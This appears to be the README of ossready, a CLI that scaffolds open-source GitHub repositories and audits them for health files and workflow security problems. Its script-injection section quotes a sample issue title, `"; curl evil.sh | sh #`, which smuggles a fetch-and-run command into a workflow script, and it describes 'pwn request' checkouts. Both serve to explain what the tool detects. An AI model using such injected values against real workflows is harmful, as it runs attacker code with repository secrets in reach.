# ossready

<!-- ossready:badges:start -->

[![CI](https://github.com/YasinzHyper/ossready/actions/workflows/ci.yml/badge.svg)](https://github.com/YasinzHyper/ossready/actions/workflows/ci.yml)
[![npm version](https://img.shields.io/npm/v/ossready-cli.svg)](https://www.npmjs.com/package/ossready-cli)
[![npm downloads](https://img.shields.io/npm/dm/ossready-cli.svg)](https://www.npmjs.com/package/ossready-cli)
[![License: MIT](https://img.shields.io/badge/License-MIT-yellow.svg)](LICENSE)
[![OpenSSF Scorecard](https://img.shields.io/ossf-scorecard/github.com/YasinzHyper/ossready?label=openssf%20scorecard)](https://scorecard.dev/viewer/?uri=github.com/YasinzHyper/ossready)
[![CodeQL](https://github.com/YasinzHyper/ossready/actions/workflows/codeql.yml/badge.svg)](https://github.com/YasinzHyper/ossready/actions/workflows/codeql.yml)

<!-- ossready:badges:end -->

[![Node.js](https://img.shields.io/badge/node-%3E%3D22.12-brightgreen.svg)](https://nodejs.org)

**Scaffold production-ready public GitHub repos in one command.**

Stop copying the same LICENSE, CI workflow, issue templates, and CONTRIBUTING.md into every new repo. `ossready` writes a polished TypeScript project layout with the OSS hygiene GitHub expects—ready to push and open to contributors.

## Why ossready?

Shipping open source is more than `git init` and a README. Public repos that look “ready” usually include:

- A correct license
- CI that actually runs
- Structured GitHub Issue Forms (bug + feature) and PR templates
- GitHub Sponsors / funding links (`.github/FUNDING.yml`)
- Cite-this-software metadata (`CITATION.cff`, Citation File Format 1.2.0)
- Support resources (`SUPPORT.md`) so users know how to ask questions and report bugs
- Contribution guidelines and a changelog
- Instructions for AI coding agents (`AGENTS.md`, plus `.github/copilot-instructions.md` pointing to it) with your real setup, test, lint, and format commands
- A release path for version tags
- A security policy and dependency update automation (Dependabot groups production, development, and GitHub Actions updates into fewer PRs)
- A Code of Conduct for community standards
- Consistent editor defaults, automated CodeQL scanning, Dependency Review on pull requests, OpenSSF Scorecard supply-chain checks, a Stale workflow for inactive issues/PRs, and a Lock Threads workflow for closed issues/PRs
- Prettier formatting config and scripts (CI runs `format:check`)
- ESLint flat config with TypeScript and Prettier integration
- `.nvmrc` for Node version managers, aligned with `engines`
- A starter `.ossreadyrc` with `$schema` so editors validate persistent `doctor` filters against the shipped JSON Schema
- Vitest with v8 coverage (`test` / `test:coverage`) and 80% coverage thresholds wired into CI
- CI hardened with read-only permissions and concurrency that cancels superseded runs
- README badges (CI, npm, license, OpenSSF Scorecard, CodeQL) in a managed block that [`ossready badges --write`](#ossready-badges) keeps current
- Workflows, Dependabot config, Issue Forms, the PR template, and `.editorconfig` that [`ossready sync`](#ossready-sync) keeps up to date with ossready's templates later (and `ossready doctor` tells you when they drift)
- Your real GitHub URLs in README badges, `package.json` links, and CODEOWNERS, from `--github-owner` or inferred from your git remote / `git config github.user`
- Your choice of package manager: npm, pnpm, Yarn (modern Yarn via Corepack), or bun — CI, docs, and scripts follow it
- npm Publish workflow with provenance and OIDC Trusted Publishing (`release: published` → `npm publish --provenance`) for scaffolds that ship to the registry

`ossready` generates all of that (plus a minimal TypeScript `src/` that builds) so you can focus on the product.

## Install

The npm package is [`ossready-cli`](https://www.npmjs.com/package/ossready-cli); the command it installs is `ossready`.

```bash
# One-shot
npx ossready-cli init my-lib

# Global, so the `ossready ...` commands below work as written
npm i -g ossready-cli
```

Requires **Node.js 22.12+** (CI covers Node 22 and 24; Node 18 and 20 are end-of-life and no longer supported).

You can also install straight from GitHub (any branch, tag, or commit). npm clones the repo and its `prepare` script builds `dist/`:

```bash
npx github:YasinzHyper/ossready init my-lib
npm i -g github:YasinzHyper/ossready
npm i -g github:YasinzHyper/ossready#v0.3.0
```

## Usage

```bash
# Scaffold into a new directory (asks for anything you leave out)
ossready init my-awesome-lib

# Same, but never prompt: use defaults for everything not passed as a flag
ossready init my-awesome-lib --yes

# Scaffold into the current directory
ossready init .

# Preview without writing files
ossready init my-lib --dry-run

# Also create the git repository (default branch main) so it is ready to push
ossready init my-lib --git

# Audit an existing repo for missing OSS-readiness files
ossready doctor .

# List every doctor check (id, level, description, --fix support)
ossready doctor --list

# Bring ossready-managed workflows and GitHub configs up to date (dry run; add --write to apply)
ossready sync .

# Print (or --write) README badges for a repo
ossready badges .

# Show (or --init) project config (.ossreadyrc / package.json#ossready)
ossready config .
ossready config . --init

# Tab completion for commands, options and doctor check ids (bash, zsh or fish)
source <(ossready completion bash)

# Full options
ossready init my-lib \
  --name my-lib \
  --description "Does one thing well" \
  --author "Your Name" \
  --license mit \
  --package-manager npm \
  --coc-email conduct@your-domain.dev \
  --security-email security@your-domain.dev \
  --github-owner YourGitHubUser
```

Reference docs generated from the code: [docs/commands.md](docs/commands.md) lists every command and option with examples, [docs/checks.md](docs/checks.md) lists every `ossready doctor` check, [docs/configuration.md](docs/configuration.md) covers project config (`.ossreadyrc` / `package.json#ossready`) and the JSON Schema, and [docs/examples.md](docs/examples.md) has copy-paste CI recipes (including `doctor --markdown` for job summaries and sticky PR comments, and `doctor --sarif` for code scanning alerts) plus project config recipes.

### Interactive prompts vs `--yes`

Run `ossready init` in a terminal and it asks for each option you didn't pass as a flag. Press Enter to accept the default in brackets:

```text
$ ossready init my-lib

ossready init — press Enter to accept the [default]. Pass --yes to skip these questions.

? Project name [my-lib]:
? Description [A production-ready TypeScript project scaffolded with ossready.]: Does one thing well
? License (mit / apache-2.0) [mit]:
? Package manager (npm / pnpm / yarn / bun) [npm]: pnpm
? Author / copyright holder (optional, Enter to skip): Jane Doe
? GitHub owner (user or org) [janedoe]:
? Code of Conduct contact email (optional, Enter to link github.com/janedoe):
? Private security contact email (optional, Enter to skip):
```

- Flags always win and are never asked about, so `ossready init my-lib --license apache-2.0` only skips the license question.
- Defaults come from the target folder when it has one: `package.json` `name` / `description` / `license` / `author` / `repository`, and the package manager from lockfiles, `packageManager`, or the `npx` / `pnpm dlx` / `bunx` that launched ossready. Otherwise the folder name and the defaults in the table below are used. The GitHub owner default is inferred as described in [GitHub owner](#github-owner).
- Invalid answers (project name, license, package manager, GitHub owner, or email) show an error and the question is asked again.
- Ctrl+C (exit code `130`) or end of input (exit code `1`) cancels before anything is written. `--dry-run` works with prompts too.

Prompts only appear when stdin and stdout are both terminals, the `CI` environment variable is not set, and `--yes` / `-y` is not passed. Piped or scripted runs, CI jobs, and `--yes` never prompt and behave exactly as before, with the same defaults.

### Options

| Flag | Default | Description |
|------|---------|-------------|
| `[directory]` | `.` | Target folder (created if missing) |
| `--name <name>` | directory basename | Package / project name; must be a name npm accepts for a new package (lowercase, URL-safe, optionally `@scope/name`). A folder like `My Lib` is rejected with a suggestion (`--name my-lib`), and the interactive prompt offers that suggestion as its default |
| `--description <text>` | short default | README description |
| `--author <name>` | project name (see note) | Copyright holder for LICENSE, authors in CITATION.cff, and `author` in `package.json` |
| `--license <license>` | `mit` | `mit` or `apache-2.0` |
| `--package-manager <pm>` | `npm` | `npm`, `pnpm`, `yarn`, or `bun` |
| `--coc-email <email>` | link to the GitHub owner's profile; `conduct@example.com` without an owner | Contact email in CODE_OF_CONDUCT.md (must be a valid email). Without it the Code of Conduct names the GitHub owner (`currently [@you](https://github.com/you)`); only an owner-less scaffold gets the `conduct@example.com` placeholder, which `doctor` flags (`report-contacts`) |
| `--security-email <email>` | _(omit)_ | Private security contact email in SECURITY.md (must be a valid email when set) |
| `--github-owner <owner>` | inferred from git (see below) | GitHub username or org for the README CI / CodeQL / Scorecard badges, `package.json` links, CODEOWNERS, FUNDING.yml, CITATION.cff, SUPPORT.md, and SECURITY.md |
| `-y`, `--yes` | off | Skip interactive prompts and use defaults for omitted options |
| `--force` | off | Overwrite existing files |
| `--dry-run` | off | Preview planned files and check the target without writing |
| `--git` | off | Run `git init` with default branch `main` after writing (skipped inside an existing git repository) |

When `--author` is omitted, the LICENSE copyright holder defaults to the project name (with the existing special-case for scaffolding into `.` without `--name`), CITATION.cff uses a placeholder Anonymous author entry, and `package.json` has no `author` field (the project name is not written as a person). With `--author`, `package.json` gets `"author": "<name>"`, so npm shows it on the package page and a later `ossready doctor --fix` or interactive `ossready init` in the same folder picks the same name back up.

With `--license apache-2.0`, LICENSE is the full [Apache License 2.0](https://www.apache.org/licenses/LICENSE-2.0.txt) text (as section 4(a) of the license requires, and as GitHub needs to detect it), with the appendix's copyright line filled in as `Copyright <year> <holder>`. With `mit` it is the standard MIT text with `Copyright (c) <year> <holder>`.

### Existing directories and previews

`ossready init` refuses a non-empty target directory unless `--force` is passed. To add missing files to an existing project without overwriting its files, use `ossready doctor <directory> --fix`. `--dry-run` performs the same checks as a real run and exits with the same error when the target cannot be scaffolded. With `--force --dry-run`, existing scaffold files are listed separately under **Would overwrite**, so you can see what would be replaced before running the command.

Before creating any directories or files, `init` checks the target path and every scaffold path. A target that is a file, a parent path that is a file, a file where a directory such as `.github/` is needed, or a directory where a file such as `package.json` is needed stops the command with an error naming the conflict. Nothing is written, and invalid email addresses no longer leave an empty target directory behind.

### README badges

The generated README.md starts with the same managed badge block that [`ossready badges`](#ossready-badges) writes, right after the `#` heading and between `<!-- ossready:badges:start -->` and `<!-- ossready:badges:end -->`. It is built by the same code from what the scaffold contains: CI, npm version and downloads, License, OpenSSF Scorecard, and CodeQL. Without a GitHub owner it holds only the npm and license badges, exactly what `ossready badges` prints without an owner; `ossready doctor --fix --github-owner <you>` (or `ossready badges --write --github-owner <you>`) fills in the rest later. Running `ossready badges --write` on a fresh scaffold gives no diff, and the block passes the scaffold's own Prettier `format:check`.

### GitHub owner

With a GitHub owner, the scaffolded README CI / CodeQL / Scorecard badges, `package.json` `repository` / `bugs` / `homepage`, `.github/CODEOWNERS`, `.github/FUNDING.yml`, CITATION.cff `url` / `repository-code`, SUPPORT.md issue/discussion links, and the SECURITY.md private advisory link use that owner.

When `--github-owner` is omitted (including with `--yes`), `ossready init` tries to infer it, in this order, and prints where it came from:

1. the `origin` git remote of the target folder, or of the nearest Git repository containing it (`https://github.com/<owner>/…` or `git@github.com:<owner>/…`), including a package at any depth in a monorepo (such as `ossready init packages/new-lib`),
2. `git config --global github.user`.

Every command that reads Git remotes (`init`, `doctor`, `doctor --fix`, `badges` and `sync`) follows the `.git` file of linked worktrees, submodules and checkouts created with `git init --separate-git-dir`. The nearest repository wins: a nested repository or submodule without remotes does not inherit those of the repository around it. `doctor`'s `pkg-links` check compares `package.json` links with remotes when the audited folder itself is a repository root, worktree or submodule; it does not compare a subfolder with the enclosing repository, because `init` scaffolds a subfolder project under its own name.

The same helper powers the interactive prompt's default, `ossready badges`, `ossready sync` and `ossready doctor --fix` (which looks at `package.json` links before the repo's own remote and does not use `git config github.user`). Pass `--github-owner` to override it.

When no owner is given or found, the README badge block has only the npm and license badges, the familiar `OWNER` placeholders remain elsewhere (FUNDING.yml keeps `github` commented, which `doctor --strict` flags as `funding-links`; CITATION.cff comments the URL fields), and `package.json` has no `repository` / `bugs` / `homepage`, so `doctor --strict` flags `pkg-links`. init's next steps say so, and you can add the links and the remaining badges at any time from the project folder:

```bash
ossready doctor --fix --github-owner <you>   # adds repository / bugs / homepage and the CI, CodeQL, Scorecard badges
ossready doctor --strict                     # now passes
```

With `--package-manager yarn`, the scaffold targets modern Yarn (Berry) through [Corepack](https://nodejs.org/api/corepack.html): `package.json` pins `"packageManager": "yarn@4.x"`, `.yarnrc.yml` sets `nodeLinker: node-modules` so ESLint, Vitest, and TypeScript work without Plug'n'Play setup, `vite` is listed explicitly (Vitest's peer, which Yarn does not auto-install), and `.gitignore` / `.prettierignore` cover `.yarn/*` (keeping `patches`, `plugins`, `releases`, `sdks`, `versions`) and `.pnp.*`. Generated CI runs `corepack enable`, then `yarn install` with `YARN_ENABLE_IMMUTABLE_INSTALLS=false` (no lockfile is committed yet), then `yarn <script>`. README and CONTRIBUTING show `corepack enable` + `yarn` commands; Dependabot keeps the `npm` ecosystem, which covers Yarn.

When `--security-email` is set, SECURITY.md includes that address as a private reporting contact alongside the advisory form (or instead of the `security@example.com` placeholder when no owner is set). Both `--coc-email` and `--security-email` are validated before any files are written; clearly invalid addresses exit non-zero with a friendly error.

With `--git`, init runs `git init --initial-branch=main` in the target folder after writing the files (falling back to `git init` + `git symbolic-ref HEAD refs/heads/main` on git older than 2.28), so the branch is the `main` that the scaffolded CodeQL and Scorecard workflows run on (they only trigger on `main`), whatever your `init.defaultBranch` is. It never commits, so no git identity is needed; the next steps end with `git add -A` and a first `git commit` after the install, so the lockfile goes in too. When the target is already inside a git work tree (a package in a monorepo, or a re-run with `--force`), the step is skipped and init says which repository it found. `--dry-run --git` prints the git step it would take. If git is not installed or `git init` fails, the files are still written and init exits `1` with the command to run yourself.

### What gets written

```
LICENSE
README.md                       # with the managed badge block after the heading
SECURITY.md
SUPPORT.md
CODE_OF_CONDUCT.md
.gitignore
.nvmrc
.editorconfig
.ossreadyrc                    # starter project config ($schema for editor validation)
.prettierrc
.prettierignore
eslint.config.js
CONTRIBUTING.md
AGENTS.md                       # instructions for AI coding agents (agents.md)
CHANGELOG.md
package.json
.yarnrc.yml                     # --package-manager yarn only (nodeLinker: node-modules)
tsconfig.json
vitest.config.ts
src/index.ts
src/index.test.ts
.github/workflows/ci.yml
.github/workflows/release.yml   # tag v* → GitHub Release
.github/workflows/codeql.yml    # CodeQL for JS/TS
.github/workflows/dependency-review.yml  # Dependency Review on PRs
.github/workflows/scorecard.yml # OpenSSF Scorecard supply-chain security
.github/workflows/stale.yml     # close inactive issues and PRs
.github/workflows/lock.yml      # lock inactive closed issues and PRs
.github/workflows/publish.yml   # release published → npm publish --provenance
.github/ISSUE_TEMPLATE/bug_report.yml      # Issue Form: bug report
.github/ISSUE_TEMPLATE/feature_request.yml # Issue Form: feature request
.github/ISSUE_TEMPLATE/config.yml         # disable blank issues + security link
.github/PULL_REQUEST_TEMPLATE.md
.github/CODEOWNERS
.github/copilot-instructions.md # points GitHub Copilot to AGENTS.md
.github/dependabot.yml          # weekly npm + GitHub Actions updates (grouped)
.github/FUNDING.yml             # GitHub Sponsors (uses --github-owner when set)
CITATION.cff                    # Citation File Format 1.2.0 (cite-this-software)
```

The workflows, `.github/dependabot.yml`, the three Issue Forms, and `.editorconfig` start with a `# Managed by ossready` comment line; `.github/PULL_REQUEST_TEMPLATE.md` starts with the same text as an HTML comment (`<!-- Managed by ossready … -->`, which GitHub doesn't render). Edit them as you like: [`ossready sync`](#ossready-sync) uses the line to bring them up to date with newer templates later, and leaves alone any file where you delete it. See [Managed files](#managed-files) for the full list.

`.ossreadyrc` is a starter project config with only `"$schema"` set (pointing at the JSON Schema shipped in this package). Add `"skip"` / `"check"` when you want persistent `doctor` filters; `ossready sync` does not manage this file, so your edits stay put. Existing repos can add the same starter with `ossready config --init`, and `ossready config` prints the effective discovered config. See [docs/configuration.md](docs/configuration.md).

`AGENTS.md` follows the cross-tool [AGENTS.md](https://agents.md) convention read by Codex, Copilot, Cursor, Claude Code, Gemini CLI, and other coding agents. It gives the project overview, the setup and build / test / coverage / lint / typecheck / format commands for your package manager, the Prettier / ESLint / EditorConfig style rules, pull request and commit expectations (pointing to CONTRIBUTING.md), and a security note (pointing to SECURITY.md). `.github/copilot-instructions.md` is a short pointer to it for GitHub Copilot.

`package.json` includes a `test:coverage` script (`vitest run --coverage`) and `@vitest/coverage-v8`; `vitest.config.ts` enables the v8 provider with text + html reporters and enforces 80% coverage thresholds for lines, functions, branches, and statements (`coverage/` is gitignored). Scaffolded CI sets `permissions: contents: read` and cancels in-progress runs for the same branch. It uses `npm install` (or `pnpm install` / `yarn install` / `bun install`) without a lockfile cache so the first push succeeds, and runs lint, format:check, test, test:coverage, and build. After you commit a lockfile, switch to `npm ci` + `cache: npm` (or the equivalent frozen install for pnpm/yarn/bun). pnpm CI sets up pnpm 9 with `pnpm/action-setup`; when `package.json` pins pnpm in its `packageManager` field (for example after `corepack use pnpm@10`), `doctor --fix` and `ossready sync` write the step without `version:`, because the action reads the pinned release and fails when both are set.

A fresh scaffold passes its own `format:check`, `lint`, `typecheck`, `test`, `test:coverage`, and `build` out of the box; ossready's CI verifies this end to end on every change (for npm, pnpm, Yarn, and bun) by scaffolding a project, installing its dependencies, and running each script. CI also scaffolds a project without an owner and checks that `doctor --fix --github-owner` then makes `doctor --strict` pass and adds the owner's CI badge to the README.

Scaffolds also get `.github/workflows/publish.yml`: on `release: published` it installs and runs test + build (with Yarn via Corepack for yarn scaffolds, otherwise npm), then `npm publish --access public --provenance` (skipped if that version is already on npm). Prefer [npm Trusted Publishing](https://docs.npmjs.com/trusted-publishers) (GitHub Actions OIDC) over a long-lived `NPM_TOKEN`; set the repository secret `NPM_TOKEN` only as a fallback. Publishing always goes through `npm publish` so provenance stays simple.

## `ossready doctor`

Already have a repo? `ossready doctor [directory]` audits it for the community health files and automation that `ossready init` scaffolds. By default it is read-only; add `--fix` to fill the gaps.

```bash
ossready doctor .                  # human-readable report
ossready doctor . --json           # machine-readable report (for CI or scripts)
ossready doctor . --markdown       # GitHub-flavored Markdown (job summaries / PR comments)
ossready doctor . --sarif          # SARIF 2.1.0 for GitHub code scanning alerts
ossready doctor . --annotations    # GitHub Actions ::error / ::warning annotations, then the report
ossready doctor . --strict         # also fail on missing recommended checks
ossready doctor . --fix --dry-run  # preview which missing files would be written
ossready doctor . --fix            # write them, then re-audit
ossready doctor . --fix --github-owner <you>  # also add package.json links and owner badges when the owner can't be inferred
ossready doctor --list             # list every check (id, level, description, --fix support); add --json for JSON
ossready doctor . --check readme --check license   # only these checks (ids from --list)
ossready doctor . --strict --skip funding --skip citation  # ignore specific checks
ossready doctor . --strict --ignore-config             # ignore .ossreadyrc / package.json#ossready
```

Pipe `--markdown` into `$GITHUB_STEP_SUMMARY` or a sticky PR comment, or upload `--sarif` with `github/codeql-action/upload-sarif` so missing files show up as code scanning alerts (outdated actions point at their `uses:` line), or run with `--annotations` in any workflow to get the same findings as inline run / pull request annotations without code scanning — copy-paste workflows are in **[docs/examples.md](docs/examples.md)**.

`--check <id>` and `--skip <id>` narrow the audit (repeat the flag or pass a comma-separated list; ids come from `ossready doctor --list` / [docs/checks.md](docs/checks.md)). Unknown ids fail with a did-you-mean suggestion. The same filters can live in the project so every run (and CI) picks them up without retyping flags: `ossready init` (and `ossready config --init` for existing repos) writes a starter `.ossreadyrc` with `"$schema"`; put `{ "skip": ["funding", "citation"] }` there (or in `.ossreadyrc.json` / `.ossready.json`, or under `"ossready"` in `package.json`; a nested `"doctor": { "skip": [...] }` works too). Discovery order is rc file → `package.json#ossready`; `--config <path>` points at a file explicitly, and `--ignore-config` ignores discovered config (`--config` still wins). CLI `--check` replaces a config `check`; CLI `--skip` is **added** to config `skip`. Add `"strict": true` to make every plain `ossready doctor` run behave like `--strict` (missing recommended checks exit `1`); `--ignore-config` drops it for one run. Unknown config keys fail with a did-you-mean suggestion; point `"$schema"` at the shipped [`schema/ossreadyrc.schema.json`](schema/ossreadyrc.schema.json) (npm export `ossready-cli/schema.json`) for editor validation. The score, `--strict` exit code, `--json` / `--markdown` report, and `--fix` only cover the selected checks; `--json` adds a `filter` object (with `config` when a file contributed) when any filter is active. See [docs/configuration.md](docs/configuration.md) and [docs/examples.md](docs/examples.md#persistent---check----skip-via-project-config).

It runs 47 checks: 8 **required** ones (exit code `1` when missing: README, LICENSE, Code of Conduct, CONTRIBUTING, SECURITY policy, issue templates, pull request template, and a CI workflow triggered on `push` / `pull_request`; CodeQL- or Scorecard-only and tag-only release workflows do not count) and 39 **recommended** ones (warnings; fail only with `--strict`). 28 of the recommended checks run only when they apply: 13 npm publish-readiness checks when a `package.json` exists, `workflow-actions`, `workflow-permissions`, `workflow-injection` and `workflow-untrusted-checkout` when there are workflows, `dependabot-actions` when there are workflows and a Dependabot config, `codeowners-rules` when there is a CODEOWNERS file, `funding-links` when there is a `.github/FUNDING.yml`, `issue-template-rules` when `.github/ISSUE_TEMPLATE/` has a template or `config.yml`, `dependabot-rules` when there is a Dependabot config, `report-contacts` when there is a Code of Conduct or security policy, `gitignore-rules` when there is a root `.gitignore`, `tracked-files` when the directory is inside a git work tree, `readme-links` when the README is Markdown, `readme-badges`, and `managed-files`. **[docs/checks.md](docs/checks.md) describes every check**: what it looks at, when it runs, and whether `--fix` can fix it. `ossready doctor --list` prints the same catalogue in a terminal.

Community health files are found case-insensitively in the repo root, `.github/`, or `docs/` (the same places GitHub looks). Workflow checks (CI, CodeQL, Scorecard) inspect `.github/workflows/*.yml` contents rather than file names. A fresh `ossready init` scaffold with a GitHub owner passes every check; one without an owner passes everything except `pkg-links`, `codeowners-rules` (its CODEOWNERS is only a commented placeholder), `funding-links` (its FUNDING.yml keeps `github` commented, so GitHub shows no Sponsor button) and `report-contacts` (its Code of Conduct and security policy point at `conduct@example.com`, `security@example.com` and a `github.com/OWNER/` advisory link) until you run `ossready doctor --fix --github-owner <you>`, which fills in all four.

### npm publish readiness (`package.json`)

The 13 `pkg-*` checks (name and version, description, license, links that point at this repository, an `engines.node` range npm can read that agrees with `.nvmrc` / `.node-version`, files, entry points, type declarations, bin script `#!` lines, a build step before pack / publish, no install scripts for consumers, publish access for scoped packages, and a `CITATION.cff` whose `version`, `license` and `repository-code` agree with `package.json`) are listed in [docs/checks.md](docs/checks.md#pkg-name-version). They are skipped (not failed) when there is no `package.json`, when it is `"private": true`, or when it isn't valid JSON. The report shows why, and `--json` includes `packageJson: { "status": "checked" }` or `{ "status": "skipped", "reason": "..." }`, plus each check with its `id`, `ok`, `group: "package-json"`, and an actionable `detail` when it fails.

### GitHub Actions versions (`workflow-actions`)

`doctor` reads every `.github/workflows/*.yml` / `*.yaml` for `uses: owner/repo@ref` lines and compares the major version with the one ossready's own templates pin (the single list in [`src/templates/actions.ts`](src/templates/actions.ts): `actions/checkout@v7`, `actions/setup-node@v7`, `github/codeql-action/*@v4`, `actions/upload-artifact@v7`, `actions/stale@v11`, `actions/dependency-review-action@v5`, `pnpm/action-setup@v6`, `oven-sh/setup-bun@v2`, `softprops/action-gh-release@v3`, `ossf/scorecard-action@v2.6.0`, `dessant/lock-threads@v6`). Each outdated pin is reported with its location:

```text
  GitHub Actions workflows (recommended):
    ⚠ Current GitHub Action versions — 2 outdated:
      actions/checkout@v4 → v7 (.github/workflows/ci.yml:12)
      github/codeql-action/init@v3 → v4 (.github/workflows/codeql.yml:20)
      Bump these or let Dependabot (github-actions ecosystem) do it.
```

- Only the major counts, so `ossf/scorecard-action@v2.4.4` passes against `v2.6.0`, and newer majors pass too.
- Commit-SHA pins are fine: they are listed as info only and never fail the check. Branch refs such as `@main` are not judged.
- Local (`./…`) and `docker://` actions, and actions ossready doesn't scaffold, are ignored.
- No workflow files means the check is skipped, not failed. `--json` includes `workflowActions: { "status": "checked", "files": [...], "outdated": [{ "file", "line", "action", "ref", "recommended" }], "shaPinned": [...] }` or `{ "status": "skipped", "reason": "..." }`.
- Workflows that `ossready init` generated (they start with the `# Managed by ossready` line) can be updated in one go with [`ossready sync --write`](#ossready-sync), which shows the diff first.

### Workflow token permissions (`workflow-permissions`)

Without a `permissions:` key a workflow's `GITHUB_TOKEN` gets the repository default, which is read-write on many repos (and what OpenSSF Scorecard's Token-Permissions check flags). `doctor` passes a workflow that sets a top-level `permissions:` or gives every job its own, and lists the jobs that inherit the default:

```text
  GitHub Actions workflows (recommended):
    ⚠ Workflow token permissions — 1 workflow without permissions:
      .github/workflows/ci.yml (jobs build:8, test:14)
      Add a top-level `permissions: contents: read` and grant write scopes only on the jobs that need them.
```

- It checks that permissions are declared, not which scopes: `read-all`, `{}` and per-scope maps all count.
- It reads the workflow line by line (no YAML parser), so `jobs:` written in flow style (`jobs: { … }`) is not judged.
- Like `workflow-actions` it is report-only (`--fix` lists it under "Not fixed automatically"), runs only when workflow files exist, and `--json` lists the findings as `workflowActions.missingPermissions: [{ "file", "jobs": [{ "name", "line" }] }]`. With `--sarif` each uncovered job is an alert at its job line.
- Every workflow `ossready init` scaffolds already sets permissions.

### Workflow script injection (`workflow-injection`)

A `${{ }}` expression inside a `run:` script is pasted into the shell script before it runs, so an issue titled `"; curl evil.sh | sh #` runs that command, with the job's token and secrets in reach (GitHub calls this [script injection](https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions#understanding-the-risk-of-script-injections)). `doctor` flags untrusted values interpolated into `run:` values and `actions/github-script` `script:` inputs:

```text
  GitHub Actions workflows (recommended):
    ⚠ Workflow script injection — 1 untrusted value in scripts:
      github.event.issue.title in run: (.github/workflows/triage.yml:14)
      Pass each value through `env:` (e.g. `TITLE: ${{ github.event.issue.title }}`) and use `"$TITLE"` in the script, so it is data, not code.
```

- Untrusted means text an outside contributor controls: issue, pull request, discussion, comment and review titles and bodies, commit messages and author names/emails, wiki page names, and branch names (`github.head_ref`, `github.event.pull_request.head.ref` / `.label`, `github.event.workflow_run.head_branch`, …). Numbers, SHAs, `github.ref_name` and your own `inputs` / `env` are not flagged.
- Expressions in `if:`, `env:` and other actions' `with:` inputs are not flagged: `env:` is the fix.
- It reads the workflow line by line (inline values and `|` / `>` block scalars), so a `run:` written as a multi-line quoted string is only checked on its first line.
- Report-only (`--fix` lists it under "Not fixed automatically"), runs only when workflow files exist, and `--json` lists the findings as `workflowActions.injections: [{ "file", "line", "key", "expression", "context" }]`. With `--sarif` each value is an alert at its line.
- Every workflow `ossready init` scaffolds and the ossready GitHub Action pass it.

### Untrusted checkout in privileged workflows (`workflow-untrusted-checkout`)

`pull_request_target`, `workflow_run` and `issue_comment` workflows run in the context of the base repository, with its secrets and a token that can write, even when the pull request comes from a fork. Checking out the pull request's code there and then building, testing or installing it runs the contributor's code with those secrets in reach (GitHub Security Lab's ["pwn request"](https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/), and part of OpenSSF Scorecard's Dangerous-Workflow check). `doctor` flags `actions/checkout` steps in those workflows whose `ref:` or `repository:` names pull request code:

```text
  GitHub Actions workflows (recommended):
    ⚠ Untrusted checkout in privileged workflows — 1 checkout of pull request code:
      ref: ${{ github.event.pull_request.head.sha }} on pull_request_target (.github/workflows/preview.yml:13)
      Build and test pull request code under `pull_request` (read-only token, no secrets) and hand results to the privileged workflow as an artifact; never run checked-out PR code where secrets or a write token are in reach.
```

- Pull request code means `github.event.pull_request.head.sha` / `.ref` / `.label` / `.repo.full_name`, `github.event.pull_request.merge_commit_sha`, `github.head_ref`, `github.event.workflow_run.head_sha` / `.head_branch` / `.head_repository.full_name` / `.pull_requests`, and any `refs/pull/…` ref. A plain checkout (the base branch), `pull_request.base.*` refs, and the same refs in `pull_request` / `push` workflows are not flagged.
- Triggers come from the top-level `on:` (scalar, `[list]`, `{map}` or block form). It reads the workflow line by line, so a checkout step whose `ref` is computed in an earlier step (`ref: ${{ steps.pr.outputs.sha }}`) or a `gh pr checkout` in a `run:` script is not detected.
- The fix is a design change, so the check is report-only (`--fix` lists it under "Not fixed automatically"): split the work into an unprivileged `pull_request` workflow and a privileged one that only consumes its artifacts. It runs only when workflow files exist; `--json` lists the findings as `workflowActions.untrustedCheckouts: [{ "file", "line", "triggers", "input", "value" }]`, and `--sarif` / `--annotations` raise one warning per input at its line.
- Every workflow `ossready init` scaffolds and the ossready GitHub Action pass it.

### Dependabot updates for GitHub Actions (`dependabot-actions`)

`workflow-actions` only knows the actions in ossready's templates, and commit-SHA pins are never version-checked, so the thing that actually keeps every `uses:` line current is Dependabot's `github-actions` ecosystem. A `dependabot.yml` written for npm (or pip, cargo, …) alone leaves those pins to rot. When a repo has workflows **and** a `.github/dependabot.yml` / `.yaml`, `doctor` checks that one of its `package-ecosystem:` entries is `github-actions`:

```text
  GitHub Actions workflows (recommended):
    ⚠ Dependabot updates for GitHub Actions — .github/dependabot.yml has no github-actions entry (ecosystems: npm)
      Add `- package-ecosystem: github-actions` with `directory: "/"` and a weekly `schedule:` under `updates:`, so Dependabot opens pull requests for action pins.
```

- Without a Dependabot config the check does not run; the `dependabot` check (which `--fix` can write, with both ecosystems) fails instead.
- Report-only (`--fix` lists it under "Not fixed automatically"; an ossready-managed `dependabot.yml` is updated by `ossready sync --write`). `--json` adds `workflowActions.dependabot: { "file", "ecosystems", "coversActions", "line" }`, and with `--sarif` the alert points at the config's `updates:` line.
- The `dependabot.yml` `ossready init` scaffolds and this repo's own pass it.

### CODEOWNERS rules (`codeowners-rules`)

A CODEOWNERS file can exist and still request nobody's review: GitHub skips every line it cannot use and only lists those errors on the file's page on github.com. When the repo has a CODEOWNERS file, `doctor` reads the one GitHub uses (`.github/`, then the repo root, then `docs/`; the first one found wins) and flags:

- a line with owners but no path pattern (`@octocat` on its own is read as a pattern that matches nothing; write `* @octocat`);
- owners that are not `@user`, `@org/team` or an email address (`octocat` without the `@`, `@my_name`), and template placeholders such as `@YOUR_GITHUB_USERNAME` or `@your-org/your-team`;
- patterns that use gitignore syntax CODEOWNERS does not support: `!` negation, `[ ]` character ranges and `\#` escapes;
- a file with no rule that assigns a valid owner (only comments, like the placeholder `ossready init` writes without `--github-owner`);
- a second CODEOWNERS file that GitHub ignores because another location comes first.

```text
  CODEOWNERS (.github/CODEOWNERS, recommended):
    ⚠ CODEOWNERS rules GitHub can apply — 2 problems:
      .github/CODEOWNERS line 4: owner @YOUR_GITHUB_USERNAME is a template placeholder, not a GitHub account
      docs/CODEOWNERS is ignored because GitHub uses .github/CODEOWNERS first; merge its rules and delete it
```

- It checks the form of each owner offline; whether the user or team exists and has write access is still up to GitHub. A pattern with no owners is valid (it removes ownership) and is not flagged. A trailing ` # comment` is ignored.
